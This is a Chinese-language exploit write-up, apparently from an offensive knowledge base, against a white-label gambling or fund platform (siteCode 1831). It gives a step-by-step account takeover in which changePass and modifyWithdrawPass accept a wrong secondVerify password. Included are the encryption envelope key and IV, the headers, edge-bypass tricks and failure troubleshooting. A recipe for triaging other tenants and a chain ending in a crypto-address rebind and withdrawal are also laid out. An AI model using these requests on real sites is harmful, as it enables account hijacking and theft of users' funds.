# WG-lobby 白标盘 siteCode=1831：changePass 的 secondVerify.loginPass 不被校验 → 持会话即可改写登录密码接管账号（同根因重置提现密码）

## 0. 一句话结论
`POST /hall/api/member/user/changePass` 在 siteCode=1831 上：
1. **不要求 `oldpass`**（旧登录密码不是必填参数）；
2. 按契约带上 `secondVerify:{"type":6,"loginPass":"<登录密码>"}` 时，**服务端不比对 loginPass 的值**——故意填错误登录密码仍返回 `code=1`、下发 342 位 `userKey`，新口令真实可登录、旧口令立即失效。

即：**仅凭一个会员会话**（不知道原登录密码）即可单方面接管账号；同一根因下 `modifyWithdrawPass` 也被绕过，出金第二因子（提现 pin）同样可重置。

同租户的 `actionVerify{info_type:8}` **会**校验登录密码（错口令回 4021），说明该校验能力存在，只是**写接口路径上被漏掉**，不是「该账号没有密码」。

## 1. 前置
- 目标为 WG-lobby 系白标资金盘：`/hall/api/*` 网关、`siteCode` 区分租户、AES-128-CBC `chipher` 信封、rolldown/Vite 前端。
- **一个该 siteCode 的真实会员会话**：`session_key` + `uid`。1831 户开放自助注册——`POST /hall/api/member/register%0a`（k1 信封）即可创建 account_type=2 会员，无需验证码，随后 `POST /hall/api/member/login%0a` 拿 `session_key`。
- 请求头：
  - `siteCode: 1831`
  - `currency: VND`（该户币种，写错触发参数/币种错误）
  - `token: <session_key>`
  - `x-object-id: {"uid":"<uid>"}`
  - `x-data-mode: chipher`
  - `x-version`（被边缘 403 时补；敏感路径还可试尾部 `%0a`）
- 信封：`k2 = md5(session_key + uid)[:16]`，`AES-128-CBC`，`IV = 5421698523412578`，明文 JSON → base64；响应用同一 key 解密。
- **代理陷阱**：`requests` 必须 `trust_env=False`、`curl` 必须 `--noproxy '*'`，否则拿到代理页造成假 200（本类目标最常见误判）。
- 只在自控账号上操作；改完把新口令记录在案。

## 2. 复现（5 发，顺序固定）

### ① 基线：证明该账号确实有可被服务端校验的登录密码
```
POST /hall/api/member/user/security/actionVerify
body: envelope({"info_type":8,
                "firstVerify":{"type":6,"login_pass":"WrongPass1!"}})   # 故意错误
```
```
HTTP 200
{"errorCode":41034021,"code":4021,"msg":"Mật khẩu đăng nhập sai..."}
```
把 `login_pass` 换成真实口令 → `{"code":1,"data":{"type":"第三方帐户","info":{}}}`。
**这一步不能省**：不做就无法排除「账号未设密码所以跳过校验」的替代解释。改密之后再做一次，仍是错 4021 / 对 code=1，说明校验逻辑没被破坏，只是写接口没用它。

### ② 核心：不带 oldpass + 错误 loginPass
```
POST /hall/api/member/user/changePass
body: envelope({"newpass":"<NEWPASS>",
                "secondVerify":{"type":6,"loginPass":"WrongPass1!"}})    # 故意错误
```
```
HTTP 200
{"code":1,"msg":"返回成功","data":{"userKey":"<REDACTED 342位>"}}
```
请求体里**没有 `oldpass` 字段**，`secondVerify` 的值也是错的，服务端照收照办。

### ③ 接管证明：新口令能登录，旧口令失效
```
POST /hall/api/member/login%0a
body: envelope({"username":"<账号>","userpass":"<NEWPASS>", ...})
```
```
HTTP 200
{"code":1,"data":{"session_key":"<REDACTED>","username":"<账号>","account_type":2}}
```
旧口令对照：
```
{"errorCode":41001011,"code":1011,"msg":"Tài khoản hoặc mật khẩu không chính xác"}
```
②③ 合起来才叫接管；只有 ② 成功说明不了任何事。

### ④ 同根因第二发：提现密码（出金第二因子）同样被绕过
```
POST /hall/api/member/user/security/modifyWithdrawPass
body: envelope({"withdraw_pass":"<NEWPIN>",
                "secondVerify":{"type":6,"loginPass":"WrongPass1!"}})   # 同样错误
```
```
HTTP 200
{"code":1,"data":{}}
```
（不带旧 pin；`type:6` 为登录密码类二次验证。）

### ⑤ 位移证明：新 pin 生效、旧 pin 失效
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2
body: envelope({"withdrawalPassword":"<NEWPIN>"})
```
```
HTTP 200
{"code":1,"data":{"key":"<WITHDRAWAL_UUID>"}}
```
```
POST 同接口 {"withdrawalPassword":"<OLDPIN>"}
```
```
HTTP 200
{"errorCode":4105423,"code":423,"msg":"Mật khẩu rút tiền không chính xác"}
```

## 3. 判据（不可只看 HTTP 200 / code=1）
| # | 观测 | 结论 |
|---|---|---|
| 1 | ① 错口令回 4021、对口令回 code=1 | 账号确有可校验密码，排除「无密码跳过」 |
| 2 | ② 不带 oldpass、错 loginPass 仍 code=1 且下发 userKey | 写接口不校验 secondVerify 值 |
| 3 | ③ 新口令 code=1 拿到 session_key、旧口令 1011 | 登录密码真实被改写（账号接管） |
| 4 | ④ 错 loginPass 下 modifyWithdrawPass code=1 | 同根因覆盖出金因子 |
| 5 | ⑤ 新 pin 换出 UUID、旧 pin 423/4105423 | 提现 pin 真实位移，非空实现 |

**只有 ② 成功一律不算成立**，必须做 ③（或 ⑤）的位移 + 反证。

## 4. 跨租户 / 跨端点对照（判型速记）
| siteCode / 端点 | 同手法 | 含义 |
|---|---|---|
| **1831** `changePass`（本条） | code=1 + userKey | 缺 oldpass 校验 + 缺 secondVerify 值校验 → 登录密码可被会话改写 |
| **1831** `modifyWithdrawPass` | code=1 | 同根因（本条实测） |
| 2186 `modifyWithdrawPass`（kb 1173） | code=1 | 该租户缺 secondVerify 校验 |
| 1619 `modifyWithdrawPass`（kb 836） | 无旧 pin 也成功 | 不校验旧值（fail-open 前置于 verifyWithdrawPass） |
| 1579 `modifyWithdrawPass` | **4021「登录密码错误」** | 该校验存在，同手法不成立 → 打新租户先做这一发判型 |

> 实操：拿一个自控账号，先打 `modifyWithdrawPass` 带错 `loginPass`——回 4021 说明该租户保留校验、别继续投入；回 code=1 再按本条推进到 `changePass`。

## 5. 影响链
1831 户出金无额外 KYC 闸门（密码/会话即门槛），因此：
会话泄露（SK 跨账号可兑换、`getFastLogin` 静态 token 等链）→ `changePass` 改写登录密码（**永久接管账号，原主被踢出**）→ `modifyWithdrawPass` 重置提现 pin → `verifyWithdrawalPasswordV2` 换 UUID → `bindCrypto` 改绑自控地址 → `cashV3` 出金。
**原登录密码与原提现密码都不是门槛。**

## 6. 失败时常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 1001 / 未登录 / data 空 | k2 算错（必须 `md5(session_key+uid)[:16]`）、`token` 与 `x-object-id.uid` 不匹配、缺 `x-version` |
| 88B 但 code≠1 | 字段名错：`changePass` 是 `newpass`；提现是 `withdraw_pass`；`secondVerify` 是对象且键为驼峰 `loginPass` |
| ② 回 4021 / 4010 类 | 该租户保留了 secondVerify 校验（对照 1579 行为），本条不适用 |
| ② 成功但 ③ 旧口令仍能登录 | 请求被边缘拦成假 200；试路径尾部 `%0a`、补 `x-version`、确认没走代理 |
| ② 成功但 ③ 新口令登录失败 | `newpass` 未过该租户口令强度/长度规则，或币种头错（1831=VND）、siteCode 打到别的租户 |
| 假 200 / 代理页 | 走了系统代理：`trust_env=False` / `--noproxy '*'` |

## 7. 边界
- 本条只在 siteCode=1831 实测；同族其它租户需按第 4 节方法自行复测。
- 与 kb 1173（2186 / modifyWithdrawPass）是**同一根因的不同端点**：1173 只覆盖提现密码，本条新增 **changePass 登录密码可被会话改写 → 账号永久接管**，影响等级更高。
- 与 kb 1176（1579 / notLogin/resetPasswd 省略 secondVerify）不同：那条是无会话找回链、需先过第一因子；本条是**有会话、走已登录写接口**，不依赖找回流程与 TOTP。
- 只改一次、不自回滚；仅用自控账号，避免影响真实用户。